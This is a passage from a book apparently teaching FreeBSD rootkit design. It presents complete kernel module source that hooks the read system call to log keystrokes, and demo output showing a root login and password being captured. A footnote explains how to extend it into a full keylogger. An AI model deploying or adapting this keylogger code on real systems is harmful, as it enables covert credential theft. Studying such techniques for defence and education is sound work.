Keystroke Logging

Now let's look at a more interesting (but still somewhat trivial) example of a system call hook.

Keystroke logging is the simple act of intercepting and capturing a user's keystrokes. In FreeBSD, this can be accomplished by hooking the read system call.[[2](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch02s02.html#ftn.CHP-2-FN-2)] As its name implies, this call is responsible for reading in input. Here is its C library definition:

#include <sys/types.h>
#include <sys/uio.h>
#include <unistd.h>

ssize_t
read(int fd, void *buf, size_t nbytes);

The read system call reads in nbytes of data from the object referenced by the descriptor fd into the buffer buf. Therefore, in order to capture a user's keystrokes, you simply have to save the contents of buf (before returning from a read call) whenever fd points to standard input (i.e., file descriptor 0).

For example, take a look at Listing 2-2:

#include <sys/types.h>
#include <sys/param.h>
#include <sys/proc.h>
#include <sys/module.h>
#include <sys/sysent.h>
#include <sys/kernel.h>
#include <sys/systm.h>
#include <sys/syscall.h>
#include <sys/sysproto.h>


/*
 * read system call hook.
 * Logs all keystrokes from stdin.
 * Note: This hook does not take into account special characters, such as
 * Tab, Backspace, and so on.
 */
static int
read_hook(struct thread *td, void *syscall_args)
{
        struct read_args /* {
                int     fd;
                void    *buf;
                size_t  nbyte;
        } */ *uap;
        uap = (struct read_args *)syscall_args;

        int error;
        char buf[1];
        int done;

        ❶error = read(td, syscall_args);

        ❷if (error || (!uap->nbyte) || (uap->nbyte > 1) || (uap->fd != 0))
                ❸return(error);

        ❹copyinstr(uap->buf, buf, 1, &done);
        printf("%c\n", buf[0]);

        return(error);
}

/* The function called at load/unload. */
static int
load(struct module *module, int cmd, void *arg)
{
        int error = 0;

        switch (cmd) {
        case MOD_LOAD:
                /* Replace read with read_hook. */
                sysent[SYS_read].sy_call = (sy_call_t *)read_hook;
                break;

        case MOD_UNLOAD:
                /* Change everything back to normal. */
                sysent[SYS_read].sy_call = (sy_call_t *)read;
                break;

        default:
                error = EOPNOTSUPP;
                break;
        }

        return(error);
}

static moduledata_t read_hook_mod = {
        "read_hook",            /* module name */
        load,                   /* event handler */
        NULL                    /* extra data */
};

DECLARE_MODULE(read_hook, read_hook_mod, SI_SUB_DRIVERS, SI_ORDER_MIDDLE);

Listing 2-2: read_hook.c

In Listing 2-2 the function read_hook first ❶ calls read to read in the data from fd. If this data is ❷ not a keystroke (which is defined as one character or one byte in size) originating from standard input, then ❸ read_hook returns. Otherwise, the data (i.e., keystroke) is ❹ copied into a local buffer, effectively "capturing" it.
Note

In the interest of saving space (and keeping things simple), read_hook simply dumps the captured keystroke(s) to the system console.

Here are the results from logging into a system after loading read_hook:

login: root
Password:
Last login: Mon Mar 4 00:29:14 on ttyv2


root@alpha ~# dmesg | tail -n 32
r
o
o
t

p
a
s
s
w
d
. . .

As you can see, my login credentials—my username (root) and password (passwd)[[3](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch02s02.html#ftn.CHP-2-FN-3)]—have been captured. At this point, you should be able to hook any system call. However, one question remains: If you aren't a kernel guru, how do you determine which system call(s) to hook? The answer is: you use kernel process tracing.

[[2](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch02s02.html#CHP-2-FN-2)] 2 Actually, to create a full-fledged keystroke logger, you would have to hook read, readv, pread, and preadv.

[[3](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch02s02.html#CHP-2-FN-3)] 3 Obviously, this is not my real root password.